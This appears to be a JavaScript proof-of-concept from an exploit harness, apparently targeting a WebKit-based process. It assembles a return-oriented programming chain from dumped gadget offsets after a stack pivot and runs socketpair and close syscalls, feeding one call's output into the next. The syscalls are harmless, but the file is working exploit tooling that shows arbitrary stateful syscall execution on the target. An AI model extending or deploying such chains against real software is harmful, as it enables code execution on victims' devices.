// probe180 — stateful raw ROP chain proof.
//
// The harness's native_call is unusable post-pivot, but the module dump gives
// us stateful gadgets the harness lacked:
//   mov rax, [rdi] ; ret              (wk_mov_rax_ptr_rdi, 0x9b7e7)
//   mov rdi, rax ; mov rax, rdi ; ret (wk_mov_rdi_rax,     0x205b80b)
//
// A `raw` plan can therefore feed a syscall's output buffer into the next
// call.  This probe:
//   socketpair(AF_UNIX, SOCK_STREAM, 0, sv)   -> sv[0], sv[1]
//   rdi = sv[0]                                (mov rax,[sv]; mov rdi,rax)
//   close(sv[0])
//   store close()'s return in out
//
// Expected:
//   POC_OUT tag=sv  = two fds (e.g. 05000000 06000000)
//   POC_OUT tag=out = 0000000000000000  (close succeeded on the loaded fd)
const p180_SYS_SOCKETPAIR = 0x87;
const p180_SYS_CLOSE = 6;
const p180_AF_UNIX = 1;
const p180_SOCK_STREAM = 1;

function poc_run() {
  const T = native_context.targets;
  const sv = malloc(8);
  const out = malloc(8);
  for (let i = 0; i < 8; i++) {
    write8(sv + i, 0);
    write8(out + i, 0);
  }

  const raw = [];
  const e = (x) => raw.push(x);

  // socketpair(AF_UNIX, SOCK_STREAM, 0, sv)
  e(T.pop_rax); e(p180_SYS_SOCKETPAIR);
  e(T.pop_rdi); e(p180_AF_UNIX);
  e(T.pop_rsi); e(p180_SOCK_STREAM);
  e(T.pop_rdx); e(0);
  e(T.pop_rcx); e(sv);
  e(T.syscall_wrapper);

  // rdi = sv[0]
  e(T.pop_rdi); e(sv);
  e(T.mov_rax_ptr_rdi);
  e(T.mov_rdi_rax);

  // close(fd0)
  e(T.pop_rax); e(p180_SYS_CLOSE);
  e(T.syscall_wrapper);

  // store the close result
  e(T.pop_rdi); e(out);
  e(T.store_rax);

  globalThis.PROBE_OUTPUTS = [
    { addr: sv, length: 8, tag: 'sv' },
    { addr: out, length: 8, tag: 'out' },
  ];
  return [{ raw }];
}
